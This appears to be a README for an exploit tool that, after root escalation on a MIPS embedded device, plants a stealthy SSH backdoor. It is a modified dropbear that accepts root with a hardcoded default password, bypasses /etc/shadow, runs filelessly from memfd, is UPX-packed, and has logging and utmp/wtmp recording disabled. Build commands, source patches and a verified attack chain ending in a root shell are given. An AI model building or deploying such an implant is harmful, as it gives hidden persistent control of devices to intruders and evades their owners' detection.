# Embedded dropbear

`exp` carries a UPX-packed static dropbear and is itself UPX-packed.  After the exploit
succeeds the daemon starts it on **port 22**, then serves the rootd socket as
before.  No command-line options are needed.

## Artifact

```text
dropbear 2022.83, musl (musl.cc GCC 11.2.1), MIPS32 big-endian, static, stripped
raw   274,976 bytes
UPX   138,816 bytes   exp/dropbear-mips.upx
```

`exp` (UPX) is 197,400 bytes.

## Behaviour

- Port 22, IPv4, bound by the root daemon.
- Password authentication only.  No authorized_keys, no pubkey auth.
- Root ignores `/etc/shadow`: the daemon compares the supplied password with
  `EXP_ROOT_PW`; if unset, the fixed default is `useradmin`.
- Ed25519 host key only, stored at `/data/dropbear_ed25519_host_key`.
  Dropbear generates it atomically on the first connection (`-R`) and reuses
  it for every later connection and reboot.
- The UPX blob is copied into a `memfd`, then executed with `fexecve`
  (fallback: `/proc/self/fd/N`).  The UPX stub self-extracts in RAM.  No
  dropbear binary is written to `/var/tmp` or any other filesystem.
- `exp` itself is UPX-packed, so the kernel's UPX stub unpacks it before
  `main()` runs.  Nested UPX (exp + dropbear) was verified on the vendor VM.
- The daemon still speaks the rootd protocol, so the same binary works as
  `su`:

```sh
/tmp/exp              # interactive root shell
/tmp/exp -c 'id'      # one command
```

The first run performs the exploit, starts dropbear, and then serves the
rootd socket.  Later runs skip the exploit and connect to the daemon.

## Build

```sh
cd exp
./build-dropbear.sh          # downloads dropbear-2022.83, writes dropbear-mips.upx
make                         # relinks exp and UPX-packs it
make UPX=true                # raw exp for debugging
```

Source changes:

```text
localoptions.h
  DROPBEAR_RSA/RSA_SHA1/RSA_SHA256/DSS/ECDSA/ECDH/SK_KEYS = 0
  DROPBEAR_ED25519 = 1
  ED25519_PRIV_FILENAME = "/data/dropbear_ed25519_host_key"
  DROPBEAR_CHACHA20POLY1305 = 1, AES/3DES/CTR/CBC/GCM = 0
  DROPBEAR_CURVE25519 = 1, DH group1/14/16 = 0
  DROPBEAR_SHA2_256_HMAC = 1, SHA1/MD5/SHA512 HMAC = 0
  DROPBEAR_CLIENT = 0
  DROPBEAR_SVR_PUBKEY_AUTH = 0
  DROPBEAR_X11FWD/AGENTFWD/LOCALTCPFWD/REMOTETCPFWD = 0
  DROPBEAR_USER_ALGO_LIST = 0, DO_MOTD = 0

svr-authpasswd.c
  only root is accepted; the password path bypasses /etc/shadow and compares
  against getenv("DROPBEAR_ROOT_PASSWORD").  crypt()/libtommath are dropped.

crypto_desc.c
  mp_rand_source() is compiled only with ECC/DH, so libtommath is not linked.
```

Configure:

```text
--enable-static --disable-zlib --disable-syslog --disable-shadow
--disable-lastlog --disable-utmp --disable-utmpx --disable-wtmp --disable-wtmpx
--disable-pututline --disable-pututxline --disable-harden
CFLAGS  -Os -march=mips32 -mabi=32 -fno-pie -ffunction-sections -fdata-sections
LDFLAGS -static -no-pie -Wl,--gc-sections -s
```

The daemon runs:

```text
dropbear -R -p 22 -P /dev/null
```

The build needs UPX 5.x at `toolchain/upx` (or `make UPX=/path/to/upx`).
UPX's MIPS big-endian stub must be executable; it was tested on kernel 4.1.45
from both ext2 and memfd.

Verified in the vendor QEMU image: low-privilege shell -> exploit -> `su`
command works -> `ssh root@<device>` with the `EXP_ROOT_PW` password returns
`uid=0(root)`.
